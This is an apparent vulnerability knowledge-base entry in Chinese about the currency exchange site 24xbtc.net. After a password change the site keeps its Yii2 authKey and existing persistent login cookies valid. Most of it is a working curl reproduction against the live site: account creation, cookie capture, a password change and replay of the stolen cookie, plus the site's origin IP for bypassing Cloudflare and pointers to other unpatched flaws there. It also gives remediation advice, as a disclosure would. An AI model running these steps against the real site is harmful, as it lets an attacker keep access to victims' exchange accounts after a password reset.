# 24xbtc.net（Yii2 换汇所）改密不轮换 authKey、不吊销既有会话

## 一句话

`POST /settings` 改密成功后，账号级 `authKey` 原值不变，其它会话与已签发的 `_identity-site` 持久身份 cookie（`Max-Age=604800`）全部继续 200 有效。受害者「改密止损」在本站不成立：改密前窃得的 cookie 在改密后仍能完整访问账号。签名不可伪造（穷举零命中），所以这是**不可撤销性**缺陷（medium），不是伪造/越权（非 critical）。

## 前置条件

- 两个可正常登录的自有账号。本站 `/register` **无邮箱验证、无验证码、注册即登录**，可即时造号；或者受害者已登录过一次并留下 `_identity-site` cookie（HttpOnly，但可经明文信道/日志/终端失窃/其它漏洞获得）。
- 建议 `curl -sk --noproxy '*'` 直连；Cloudflare 质询/改写时用 `--resolve 24xbtc.net:443:<源站IP>` 钉源站（见 kb#28247）。
- 串行请求，不做批量；改密只打自建账号。

## 关键结构：`_identity-site` cookie

```
Set-Cookie: _identity-site=<65 位 hex 签名>:2:{i:0;s:14:"_identity-site";i:1;s:47:"[<uid>,"<AUTHKEY>",604800]";};
            Max-Age=604800; path=/; HttpOnly; SameSite=Lax      # 注意：无 Secure
```

url-decode 后 payload 是 PHP serialize 的 Yii2 identity 数组 `[user_id, authKey, duration]`，`duration=604800`。`authKey` 是**账号级静态值**：同一账号多次登录、改密前后都是同一串。

> 本条实测中 `authKey` 属测试账号的会话签名密钥，正文按 `<AUTHKEY>` 占位；复现时从自己的 cookie 里现取。

解析片段：

```python
import re, urllib.parse
raw = urllib.parse.unquote(cookie_value)          # cookie 原值
m = re.search(r's:\d+:"\[(\d+),"([^"]+)",(\d+)\]"', raw)
uid, authkey, duration = m.groups()                # 例：('645', '<AUTHKEY>', '604800')
```

## 复现步骤

### 0) 指纹

```bash
H='https://24xbtc.net'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/login %{http_code}\n'    "$H/login"     # 期望 200
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/register %{http_code}\n' "$H/register"  # 期望 200
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/gii %{http_code}\n'      "$H/gii"       # 期望 403（Yii2 模块存在但受限）
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/debug %{http_code}\n'    "$H/debug"     # 期望 403
```

### 1) 注册一个可控账号（无邮箱验证）

```bash
J=ck.txt
curl -sk --noproxy '*' -A "$UA" -c $J "$H/register" -o reg.html
CSRF=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' reg.html | head -1 | sed 's/.*value="//;s/"//')
L="qa$(date +%s)x"
curl -sk --noproxy '*' -A "$UA" -b $J -c $J -D - -o /dev/null -X POST "$H/register" \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode "RegisterForm[login]=$L" \
  --data-urlencode "RegisterForm[email]=$L@probe-mail.example" \
  --data-urlencode "RegisterForm[password]=<P0>" \
  --data-urlencode "RegisterForm[repeat_password]=<P0>" \
  --data-urlencode "RegisterForm[service_rules]=1"
# 期望 302 Location: $H/referral，无验证码无邮箱验证
```

### 2) 会话 S1 登录并保存 cookie 原值

```bash
curl -sk --noproxy '*' -A "$UA" -c s1.txt "$H/login" -o log1.html
C1=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' log1.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -A "$UA" -b s1.txt -c s1.txt -D - -o /dev/null -X POST "$H/login" \
  --data-urlencode "_csrf-site=$C1" \
  --data-urlencode "LoginForm[login]=$L" \
  --data-urlencode "LoginForm[password]=<P0>" \
  --data-urlencode "LoginForm[remember_me]=1"
S1=$(grep _identity-site s1.txt | awk '{print $7}')     # 改密前 cookie，务必留存
```

### 3) 会话 S2 独立登录 → 比对 authKey（证明账号级静态）

```bash
# 同上流程，用另一个 cookie jar s2.txt 再登录一次
# 解析 s1/s2 两枚 cookie 的 authKey：两者逐字相同 ⇒ authKey 不是每会话随机
```

### 4) 用 S2 真实改密

```bash
curl -sk --noproxy '*' -A "$UA" -b s2.txt -c s2.txt "$H/settings" -o set.html
C2=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' set.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -A "$UA" -b s2.txt -c s2.txt -D - -o /dev/null -X POST "$H/settings" \
  --data-urlencode "_csrf-site=$C2" \
  --data-urlencode "ChangePasswordForm[old_password]=<P0>" \
  --data-urlencode "ChangePasswordForm[new_password]=<P1>" \
  --data-urlencode "ChangePasswordForm[repeat_new_password]=<P1>"
# 期望 302 Location: $H/settings
```

### 5) 核心判据：旧会话 / 旧 cookie 重放

```bash
# 5a 旧会话（S1 原 jar，未做任何改动）
curl -sk --noproxy '*' -A "$UA" -b s1.txt -D - "$H/settings" -o after.html
grep -oE '<title>[^<]*</title>' after.html
grep -c "$L@probe-mail.example" after.html        # 期望 >0（账号/邮箱回显）

# 5b 决定性：把 S1 的 cookie 原值放进全新会话（模拟另一台机器 / 攻击者机器）
curl -sk --noproxy '*' -A "$UA" -H "Cookie: _identity-site=$S1" \
  -D - "$H/settings" -o replay.html
# 期望 HTTP 200，页面仍显示该账号（authed=True）
```

### 6) 落地复核（否则无法排除空操作）

```bash
# 新口令 <P1> 能登录 = True；旧口令 <P0> 能登录 = False
# 只有这一步成立，前面 5) 的 200 才说明「改密生效但旧会话不失效」
```

### 7) 改密后再登录一次 → authKey 是否轮换

```bash
# 用 <P1> 登录，decode cookie：authKey 应与步骤 2 的逐字相同 ⇒ 未轮换
```

## 判据

1. **口令确实变了**：新口令登录成功、旧口令登录失败。这是整个结论的地基，缺此步则一切 200 都可能是「改密没生效」。
2. **旧会话仍有效**：改密前的 S1 对 `/settings` 返回 200 且页面回显账号/邮箱（实测 34306B）。
3. **旧 cookie 跨会话重放仍有效**：把 `_identity-site` 原值注入全新会话仍 200、身份正确 ⇒ 该 cookie 本身是自足 bearer 凭证，服务端没有「会话代次」概念。
4. **authKey 未轮换**：改密后重新登录得到的 authKey 与改密前一致；两次独立登录的 authKey 也一致 ⇒ 它是账号级静态值，不是每会话随机。
5. **签名不可伪造**（负向对照，定级用）：篡改 uid / authKey / duration / 整体换 payload / head 全零 / 去 head，六种全部 302 跳 `/login`；md5/sha1/sha256/sha384/sha512 × 多种 payload 表示 × 多偏移 + hmac 候选 key 全部零命中 ⇒ 不能凭 uid 造 cookie，因此不是 critical。

## 失败时的常见原因

1. **用改密后重新登录的新 cookie 去测** → 必然 200，是假阳性。必须保存「改密前」的 cookie 原值再测。
2. **没做「新旧口令登录」复核** → 无法排除改密请求其实失败（旧口令错、复杂度不足、CSRF 不匹配都只表现为 302 回 /settings）。
3. **CSRF 与会话不配对**：Yii2 的 `_csrf-site` 绑定当前会话，`-b`/`-c` 必须同一 cookie jar；用 S2 取 token 却拿 S1 的 cookie 发 → 400。
4. **漏传 `LoginForm[remember_me]=1`** 只拿到 session cookie（无 `Max-Age`），关浏览器即失效；本条要测的是持久 cookie。
5. **走平台 mitm 代理 / Cloudflare 质询** → 响应被改写或 TLS EOF，得出全阴性假结论；`--noproxy '*'`，必要时 `--resolve` 钉 159.198.79.36。
6. **只测「登出」**：`/logout` 只清当前浏览器 cookie，服务端同样不吊销，别把登出当吊销证据。

## 影响与边界

- **改密无法止损**：任何在改密前拿到 `_identity-site` 的一方（无 `Secure` 标 → 明文 HTTP 可被截；全站无 `Strict-Transport-Security`；另可来自日志/终端失窃/其它读侧漏洞）在受害者改密后仍保持完整账号访问，最长 7 天（`Max-Age=604800`）且可通过继续使用无限续期。
- **没有「登出所有设备」** 类入口：用户中心只有 `/settings`、`/withdrawal`、`/referral`，不提供会话管理。
- **不构成伪造/接管**：签名验证有效，无法凭 uid 造 cookie，也不能跨账号复用（改 uid → 302 /login）。因此定级 medium：需要 cookie 先泄露，缺陷在于泄露后不可撤销。
- 与同站其它问题叠加会放大：注册零验证（kb#28277）提供低成本造号面；源站可直连绕过 CF（kb#28247）使 cookie 可经明文/直连信道获得。

## 修复建议

1. 改密时轮换 `authKey`（Yii2 官方惯例是 `User::generateAuthKey()` 后重存），这会让所有基于旧 authKey 的 identity cookie 立即失效。
2. 记录会话代次/最小签发时间（`sessions_valid_after`），改密、重置、管理员强制下线时统一提升，校验时拒绝旧代次 cookie。
3. 提供「登出所有设备」，并在改密成功后默认吊销全部其它会话、向用户提示。
4. `_identity-site` 加 `Secure`；全站启用 HSTS（含 80→443 的 301 带 `Strict-Transport-Security`）。
5. 缩短 `Max-Age`（604800 → 数小时）并对持久 cookie 做滚动续期绑定设备指纹。

## 关联

- 同站注册零验证 + `/order/{token}` 匿名读单：kb#28277
- 同站订单写侧零鉴权（i-paid / remove）：kb#28263
- 同站提现零余额绕过：kb#28268
- CF 源站直连：kb#28247；源站 22/3306 暴露：kb#28248
- 同类「改密不吊销会话」跨产品先例：kb#1331（hsagamestore 无状态 JWT）、kb#1189（OnePlace refresh token 可无限续期）
- 检索词：24xbtc、Yii2、_identity-site、authKey、改密、改密不轮换、会话不吊销、remember_me、Max-Age、无 Secure、无 HSTS、session revocation、обменник、换汇所